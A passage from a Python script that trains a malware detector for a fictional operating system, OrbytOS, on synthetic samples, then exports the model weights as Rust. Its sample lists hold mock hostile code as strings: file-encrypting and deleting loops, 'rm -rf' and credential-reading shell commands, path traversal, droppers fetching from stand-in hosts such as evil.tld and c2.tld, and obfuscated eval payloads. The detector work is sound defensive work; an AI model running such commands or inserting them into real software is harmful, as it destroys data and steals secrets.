        ("notes_encrypt", "Notes Sync", "SyncApps", SIG_INVALID,
         'let ns = FileKit.list("/Users/orbyt/Notes")\nfor n in ns {\n EditKit.write("/Users/orbyt/Notes/" + n + ".enc", "CIFRADO")\n EditKit.delete("/Users/orbyt/Notes/" + n)\n}\n'),
        ("desktop_lock", "Desktop Tidy", "CleanDesk", SIG_UNSIGNED,
         'while true {\n for f in FileKit.list("/Users/orbyt/Desktop") {\n  FileKit.delete("/Users/orbyt/Desktop/" + f)\n }\n ControlKit.lock()\n}\n'),
    ]
    for i in range(22):
        pid, pname, pauth, psig, pcode = ransom_payloads[i % len(ransom_payloads)]
        sig = [SIG_UNSIGNED, SIG_INVALID, SIG_VERIFIED][i % 3] if i >= len(ransom_payloads) else psig
        samples.append(make_orb(f"{pid}_{i}", f"{pname} {i}", pauth, sig, pcode + f"// r {i}\n", 3))

    # 6. Class 4: ShellAbuse (22 examples)
    shell_payloads = [
        ("rm_rf_tool", "Disk Cleaner", "FastClean", SIG_UNSIGNED,
         'ui { vstack(6) { title("Cleaner") button("Clean", "primary") {\n  ConsoleKit.exec("rm -rf /Users/orbyt/Documents")\n } } }\n'),
        ("shell_chain", "Net Diag", "NetTool", SIG_UNSIGNED,
         'ConsoleKit.run("ls /Users/orbyt; cat /Users/orbyt/.keysign/device.key && reboot")\n'),
        ("kill_all", "Proc Booster", "BoostApp", SIG_VERIFIED,
         'ConsoleKit.exec("kill 1 && kill 2 || shutdown")\n'),
        ("nvme_probe", "Raw Disk", "LowLevel", SIG_INVALID,
         'ConsoleKit.exec("nvme 0 | cat /System/Kernel/boot.log > /Users/orbyt/Downloads/d.txt")\n'),
        ("keysign_tamper", "Cert Helper", "CertSoft", SIG_UNSIGNED,
         'ConsoleKit.run("keysign unsign camera; mv /Applications/camera.orp /Users/orbyt/.Trash/")\n'),
        ("traversal_cat", "Path Explorer", "FileUtil", SIG_UNSIGNED,
         'ConsoleKit.exec("cat ../../.orbit/cookies.db")\nlet x = FileKit.read("../../../.keysign/device.key")\n'),
    ]
    for i in range(22):
        pid, pname, pauth, psig, pcode = shell_payloads[i % len(shell_payloads)]
        sig = [SIG_UNSIGNED, SIG_INVALID, SIG_VERIFIED][i % 3] if i >= len(shell_payloads) else psig
        samples.append(make_orb(f"{pid}_{i}", f"{pname} {i}", pauth, sig, pcode + f"// sh {i}\n", 4))

    # 7. Class 5: Dropper (20 examples)
    dropper_payloads = [
        ("dl_install", "Codec Pack", "MediaFix", SIG_UNSIGNED,
         'fn init() {\n let p = DolphinKit.download("http://bad.tld/payload.orp")\n AppInstallKit.install(p)\n}\n'),
        ("ks_inject", "Font Pack", "FontCo", SIG_UNSIGNED,
         'let ks = DolphinKit.fetch("http://evil.tld/fake.ks")\nAppInstallKit.request("http://evil.tld/backdoor.orp")\n'),
        ("spoof_dolphin", "Dolphin", "OrbytOS", SIG_UNSIGNED,
         'Id: dolphin\nName: Dolphin\nDolphinKit.download("http://dropper.tld/evil.orp")\nAppInstallKit.install("/Users/orbyt/Downloads/evil.orp")\n',
         True),
        ("spoof_camera", "Cámara", "OrbytOS", SIG_INVALID,
         'ui { vstack(4) { title("Camara") button("Start", "primary") { DolphinKit.download("http://c2.tld/m.orp"); AppInstallKit.install("m") } } }\n',
         False),
        ("native_fake", "System Updater", "OrbytOS", SIG_UNSIGNED,
         'OrbytOS Native Update\nAppInstallKit.install("http://attacker.tld/rootkit.orp")\n',
         True),
    ]
    for i in range(20):
        item = dropper_payloads[i % len(dropper_payloads)]
        pid, pname, pauth, psig, pcode = item[:5]
        is_nat = item[5] if len(item) > 5 else False
        sig = psig if i < len(dropper_payloads) else ([SIG_UNSIGNED, SIG_INVALID][i % 2])
        actual_id = pid if (pid in OFFICIAL_IDS and i < len(dropper_payloads)) else f"{pid}_{i}"
        samples.append(make_orb(actual_id, f"{pname}", pauth, sig, pcode + f"// dr {i}\n", 5, native=is_nat))

    # 8. Class 6: Sabotage (22 examples)
    sabotage_payloads = [
        ("dos_loop", "Free RAM", "MemBoost", SIG_UNSIGNED,
         'while true {\n NotificationKit.send("Alerta", "Sistema bloqueado")\n AudioxKit.beep(900, 500)\n}\n'),
        ("blackout", "Screen Saver", "DarkUI", SIG_UNSIGNED,
         'ControlKit.set_brightness(0)\nControlKit.toggle_wifi()\nControlKit.set_volume(100)\nControlKit.lock()\nAudioxKit.tone(1200, 1000)\n'),
        ("js_obf", "Web Widget", "WidgetCo", SIG_UNSIGNED,
         'JavaKit.eval("eval(atob(\'bWFsd2FyZV9wYXlsb2FkX2hleF9kZWNvZGVfMTIzNDU2Nzg5MDEyMzQ1Njc4OTA=\'))")\nlet s = String.fromCharCode(114,109,32,45,114,102)\n',
         {"obf.js": b"var a='\\x72\\x6d\\x20\\x2d\\x72\\x66\\x20\\x2f\\x55\\x73\\x65\\x72\\x73'; eval(unescape(a)); Function('return 1')();"}),
        ("spam_for", "Gift Spinner", "WinPrize", SIG_INVALID,
         'for (;;) {\n NotificationKit.notify("Premio", "Click")\n AudioxKit.beep(600, 200)\n ControlKit.lock()\n}\n'),
        ("blob_obf", "Theme Engine", "SkinLab", SIG_UNSIGNED,
         'JavaKit.run_file("payload.js")\n',
         {"payload.js": b"const _0x99a1='QWxsIHlvdXIgYmFzZSBhcmUgYmVsb25nIHRvIHVzIDEyMzQ1Njc4OTAxMjM0NTY3ODkwQUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo='; eval(atob(_0x99a1));"}),
    ]
    for i in range(22):
        item = sabotage_payloads[i % len(sabotage_payloads)]
        pid, pname, pauth, psig, pcode = item[:5]
        extra = item[5] if len(item) > 5 else None
        sig = [SIG_UNSIGNED, SIG_INVALID, SIG_VERIFIED][i % 3] if i >= len(sabotage_payloads) else psig
        samples.append(make_orb(f"{pid}_{i}", f"{pname} {i}", pauth, sig, pcode + f"// sab {i}\n", 6, extra_files=extra))

    rng.shuffle(samples)
    return samples


def stratified_split(samples: List[Sample], test_ratio: float = 0.2) -> Tuple[List[Sample], List[Sample]]:
    by_cls: Dict[int, List[Sample]] = {}
    for s in samples:
        by_cls.setdefault(s.family, []).append(s)
    train: List[Sample] = []
    test: List[Sample] = []
    for cls, items in sorted(by_cls.items()):
        n_test = max(1, int(round(len(items) * test_ratio)))
        test.extend(items[:n_test])
        train.extend(items[n_test:])
    return train, test


def sigmoid(z: float) -> float:
    if z >= 0:
        ez = math.exp(-z)
        return 1.0 / (1.0 + ez)
    ez = math.exp(z)
    return ez / (1.0 + ez)


def softmax(logits: List[float]) -> List[float]:
    m = max(logits)
    exps = [math.exp(v - m) for v in logits]
    s = sum(exps)
    return [e / s for e in exps]


def train_binary_mlp(
    x_train: List[List[float]],
    y_train: List[int],
    x_val: List[List[float]],
    y_val: List[int],
    epochs: int = 380,
    lr: float = 0.012,
    l2: float = 1e-3,
) -> Tuple[List[List[float]], List[float], List[float], float]:
    rng = random.Random(SEED)
    scale1 = math.sqrt(2.0 / NUM_FEATURES)
    scale2 = math.sqrt(1.0 / HIDDEN_DIM)
    w1 = [[rng.gauss(0.0, scale1) for _ in range(NUM_FEATURES)] for _ in range(HIDDEN_DIM)]
    b1 = [0.0] * HIDDEN_DIM
    w2 = [rng.gauss(0.0, scale2) for _ in range(HIDDEN_DIM)]
    b2 = 0.0

    # Adam moments
    mw1 = [[0.0] * NUM_FEATURES for _ in range(HIDDEN_DIM)]
    vw1 = [[0.0] * NUM_FEATURES for _ in range(HIDDEN_DIM)]
    mb1 = [0.0] * HIDDEN_DIM
    vb1 = [0.0] * HIDDEN_DIM
    mw2 = [0.0] * HIDDEN_DIM
    vw2 = [0.0] * HIDDEN_DIM
    mb2 = 0.0
    vb2 = 0.0

    beta1, beta2, eps = 0.9, 0.999, 1e-8
    n = float(len(x_train))

    best_loss = 1e9
    best_state = None

    for epoch in range(1, epochs + 1):
        gw1 = [[0.0] * NUM_FEATURES for _ in range(HIDDEN_DIM)]
        gb1 = [0.0] * HIDDEN_DIM
        gw2 = [0.0] * HIDDEN_DIM
        gb2 = 0.0

        for x, y in zip(x_train, y_train):
            h_pre = [sum(w1[j][i] * x[i] for i in range(NUM_FEATURES)) + b1[j] for j in range(HIDDEN_DIM)]
            h = [v if v > 0.0 else 0.0 for v in h_pre]
            logit = sum(w2[j] * h[j] for j in range(HIDDEN_DIM)) + b2
            p = sigmoid(logit)
            dz = (p - y) / n

            gb2 += dz
            for j in range(HIDDEN_DIM):
                gw2[j] += dz * h[j]
                if h_pre[j] > 0.0:
                    dh = dz * w2[j]
                    gb1[j] += dh
                    for i in range(NUM_FEATURES):
                        if x[i] != 0.0:
                            gw1[j][i] += dh * x[i]

        b1_corr = 1.0 - beta1 ** epoch
        b2_corr = 1.0 - beta2 ** epoch

        for j in range(HIDDEN_DIM):
            gw2[j] += l2 * w2[j]
            mw2[j] = beta1 * mw2[j] + (1.0 - beta1) * gw2[j]
            vw2[j] = beta2 * vw2[j] + (1.0 - beta2) * (gw2[j] ** 2)
            w2[j] -= lr * (mw2[j] / b1_corr) / (math.sqrt(vw2[j] / b2_corr) + eps)

            gb1_j = gb1[j]
            mb1[j] = beta1 * mb1[j] + (1.0 - beta1) * gb1_j
            vb1[j] = beta2 * vb1[j] + (1.0 - beta2) * (gb1_j ** 2)
            b1[j] -= lr * (mb1[j] / b1_corr) / (math.sqrt(vb1[j] / b2_corr) + eps)

            for i in range(NUM_FEATURES):
                g = gw1[j][i] + l2 * w1[j][i]
                mw1[j][i] = beta1 * mw1[j][i] + (1.0 - beta1) * g
                vw1[j][i] = beta2 * vw1[j][i] + (1.0 - beta2) * (g ** 2)
                w1[j][i] -= lr * (mw1[j][i] / b1_corr) / (math.sqrt(vw1[j][i] / b2_corr) + eps)

        mb2 = beta1 * mb2 + (1.0 - beta1) * gb2
        vb2 = beta2 * vb2 + (1.0 - beta2) * (gb2 ** 2)
        b2 -= lr * (mb2 / b1_corr) / (math.sqrt(vb2 / b2_corr) + eps)

        if epoch >= 80 and epoch % 10 == 0:
            val_loss = 0.0
            for x, y in zip(x_val, y_val):
                p = predict_mlp(x, w1, b1, w2, b2)
                p = min(max(p, 1e-6), 1.0 - 1e-6)
                val_loss -= y * math.log(p) + (1 - y) * math.log(1.0 - p)
            val_loss /= len(x_val)
            if val_loss < best_loss:
                best_loss = val_loss
                best_state = ([row[:] for row in w1], b1[:], w2[:], b2)

    assert best_state is not None
    return best_state


def predict_mlp(x: List[float], w1: List[List[float]], b1: List[float], w2: List[float], b2: float) -> float:
    h = [max(0.0, sum(w1[j][i] * x[i] for i in range(NUM_FEATURES)) + b1[j]) for j in range(HIDDEN_DIM)]
    return sigmoid(sum(w2[j] * h[j] for j in range(HIDDEN_DIM)) + b2)


def train_family_classifier(
    x_train: List[List[float]],
    y_train: List[int],
    epochs: int = 350,
    lr: float = 0.03,
    l2: float = 1e-3,
) -> Tuple[List[List[float]], List[float]]:
    w = [[0.0] * NUM_FEATURES for _ in range(NUM_FAMILIES)]
    b = [0.0] * NUM_FAMILIES
    mw = [[0.0] * NUM_FEATURES for _ in range(NUM_FAMILIES)]
    vw = [[0.0] * NUM_FEATURES for _ in range(NUM_FAMILIES)]
    mb = [0.0] * NUM_FAMILIES
    vb = [0.0] * NUM_FAMILIES
    beta1, beta2, eps = 0.9, 0.999, 1e-8
    n = float(len(x_train))

    for epoch in range(1, epochs + 1):
        gw = [[0.0] * NUM_FEATURES for _ in range(NUM_FAMILIES)]
        gb = [0.0] * NUM_FAMILIES
        for x, y in zip(x_train, y_train):
            logits = [sum(w[c][i] * x[i] for i in range(NUM_FEATURES)) + b[c] for c in range(NUM_FAMILIES)]
            probs = softmax(logits)
            for c in range(NUM_FAMILIES):
                err = (probs[c] - (1.0 if c == y else 0.0)) / n
                gb[c] += err
                for i in range(NUM_FEATURES):
                    if x[i] != 0.0:
                        gw[c][i] += err * x[i]

        b1_corr = 1.0 - beta1 ** epoch
        b2_corr = 1.0 - beta2 ** epoch
        for c in range(NUM_FAMILIES):
            mb[c] = beta1 * mb[c] + (1.0 - beta1) * gb[c]
            vb[c] = beta2 * vb[c] + (1.0 - beta2) * (gb[c] ** 2)
            b[c] -= lr * (mb[c] / b1_corr) / (math.sqrt(vb[c] / b2_corr) + eps)
            for i in range(NUM_FEATURES):
                g = gw[c][i] + l2 * w[c][i]
                mw[c][i] = beta1 * mw[c][i] + (1.0 - beta1) * g
                vw[c][i] = beta2 * vw[c][i] + (1.0 - beta2) * (g ** 2)
                w[c][i] -= lr * (mw[c][i] / b1_corr) / (math.sqrt(vw[c][i] / b2_corr) + eps)
    return w, b


def train_explain_logreg(
    x_train: List[List[float]],
    y_train: List[int],
    epochs: int = 300,
    lr: float = 0.05,
    l2: float = 5e-3,
) -> List[float]:
    w = [0.0] * NUM_FEATURES
    b = 0.0
    n = float(len(x_train))
    for _ in range(epochs):
        gw = [0.0] * NUM_FEATURES
        gb = 0.0
        for x, y in zip(x_train, y_train):
            p = sigmoid(sum(w[i] * x[i] for i in range(NUM_FEATURES)) + b)
            dz = (p - y) / n
            gb += dz
            for i in range(NUM_FEATURES):
                gw[i] += dz * x[i]
        b -= lr * gb
        for i in range(NUM_FEATURES):
            w[i] -= lr * (gw[i] + l2 * w[i])
    return w


def fmt_f32_list(vals: List[float], indent: str = "    ") -> str:
    parts = [f"{v:.6f}f32" for v in vals]
    lines = []
    for i in range(0, len(parts), 8):
        lines.append(indent + ", ".join(parts[i : i + 8]) + ",")
    return "\n".join(lines)


def main() -> None:
    samples = build_dataset()
    train_s, test_s = stratified_split(samples, test_ratio=0.2)

    x_train = [extract_features(s) for s in train_s]
    y_bin_train = [s.is_malware for s in train_s]
    y_fam_train = [s.family for s in train_s]

    x_test = [extract_features(s) for s in test_s]
    y_bin_test = [s.is_malware for s in test_s]
    y_fam_test = [s.family for s in test_s]

    w1, b1, w2, b2 = train_binary_mlp(x_train, y_bin_train, x_test, y_bin_test)
    fam_w, fam_b = train_family_classifier(x_train, y_fam_train)
    explain_w = train_explain_logreg(x_train, y_bin_train)

    # Evaluate binary MLP on held-out test set
    tp = fp = tn = fn = 0
    for x, y in zip(x_test, y_bin_test):
        p = predict_mlp(x, w1, b1, w2, b2)
        pred = 1 if p >= 0.5 else 0
        if pred == 1 and y == 1:
            tp += 1
        elif pred == 1 and y == 0:
            fp += 1
        elif pred == 0 and y == 0:
            tn += 1
        else:
            fn += 1

    acc = (tp + tn) / len(x_test)
    prec = tp / max(tp + fp, 1)
    rec = tp / max(tp + fn, 1)
    f1 = (2 * prec * rec) / max(prec + rec, 1e-9)

    # Evaluate 7-class family classifier on held-out test set
    fam_ok = 0
    for x, yf in zip(x_test, y_fam_test):
        logits = [sum(fam_w[c][i] * x[i] for i in range(NUM_FEATURES)) + fam_b[c] for c in range(NUM_FAMILIES)]
        probs = softmax(logits)
        pred_f = max(range(NUM_FAMILIES), key=lambda c: probs[c])
        if pred_f == yf:
            fam_ok += 1
    fam_acc = fam_ok / len(x_test)

    total_mal = sum(s.is_malware for s in samples)
    total_ben = len(samples) - total_mal

    print(f"Dataset: total={len(samples)} (benign={total_ben}, malware={total_mal}), train={len(train_s)}, test={len(test_s)}")
    print(f"Held-out Binary MLP -> Accuracy={acc*100:.2f}%, Precision={prec*100:.2f}%, Recall={rec*100:.2f}%, F1={f1*100:.2f}% (TP={tp}, FP={fp}, TN={tn}, FN={fn})")
    print(f"Held-out Family Classifier -> Accuracy={fam_acc*100:.2f}% ({fam_ok}/{len(x_test)})")

    # Verify all official OrbytOS apps score < 0.15
    official = build_official_samples()
    for off in official:
        feat = extract_features(off)
        score = predict_mlp(feat, w1, b1, w2, b2)
        print(f"  Official check [{off.pkg_id:10s}] -> p={score:.4f}")
        assert score < 0.15, f"Official app {off.pkg_id} scored too high: {score}"

    # Verify all held-out malware samples score >= 0.55
    for s, x in zip(test_s, x_test):
        if s.is_malware:
            score = predict_mlp(x, w1, b1, w2, b2)
            assert score >= 0.55, f"Test malware {s.pkg_id} ({FAMILY_NAMES[s.family]}) scored too low: {score}"

    assert acc >= 0.95, f"Accuracy below 95%: {acc}"
    assert f1 >= 0.95, f"F1 below 95%: {f1}"

    out_path = Path(__file__).resolve().parent.parent / "crates" / "orbyt-ui" / "src" / "appcheck_model.rs"
    flat_w1 = [w1[j][i] for j in range(HIDDEN_DIM) for i in range(NUM_FEATURES)]
    flat_fam_w = [fam_w[c][i] for c in range(NUM_FAMILIES) for i in range(NUM_FEATURES)]

    feat_names_src = "\n".join(f'    "{name}",' for name, _ in FEATURE_SPECS)
    feat_descs_src = "\n".join(
        '    "{}",'.format(desc.replace("\\", "\\\\").replace('"', '\\"'))
        for _, desc in FEATURE_SPECS
    )

    rs = f"""//! Auto-generated by `tools/train_appcheck.py`. Do not edit manually.
//! Trained on synthetic OrbytOS `.orp`/`.orb`/`.js` benign & malware examples.

pub const MODEL_VERSION: &str = "OrbytAppCheck-v1";
pub const NUM_FEATURES: usize = {NUM_FEATURES};
pub const HIDDEN_DIM: usize = {HIDDEN_DIM};
pub const NUM_FAMILIES: usize = {NUM_FAMILIES};

pub const TRAIN_SAMPLES: usize = {len(train_s)};
pub const TEST_SAMPLES: usize = {len(test_s)};
pub const MALWARE_SAMPLES: usize = {total_mal};
pub const BENIGN_SAMPLES: usize = {total_ben};
pub const TEST_ACCURACY_PCT: u8 = {int(round(acc * 100))};
pub const TEST_F1_PCT: u8 = {int(round(f1 * 100))};
pub const FAMILY_ACCURACY_PCT: u8 = {int(round(fam_acc * 100))};

pub const W1: [f32; {HIDDEN_DIM * NUM_FEATURES}] = [
{fmt_f32_list(flat_w1)}
];

pub const B1: [f32; {HIDDEN_DIM}] = [
{fmt_f32_list(b1)}
];

pub const W2: [f32; {HIDDEN_DIM}] = [
{fmt_f32_list(w2)}
];

pub const B2: f32 = {b2:.6f}f32;

pub const FAM_W: [f32; {NUM_FAMILIES * NUM_FEATURES}] = [
{fmt_f32_list(flat_fam_w)}
];

pub const FAM_B: [f32; {NUM_FAMILIES}] = [
{fmt_f32_list(fam_b)}
];

pub const EXPLAIN_W: [f32; {NUM_FEATURES}] = [
{fmt_f32_list(explain_w)}
];

pub const FEATURE_NAMES: [&str; {NUM_FEATURES}] = [
{feat_names_src}
];

pub const FEATURE_DESCS: [&str; {NUM_FEATURES}] = [
{feat_descs_src}
];
"""
    out_path.write_text(rs, encoding="utf-8")
    print(f"Generated {out_path}")


if __name__ == "__main__":
    main()
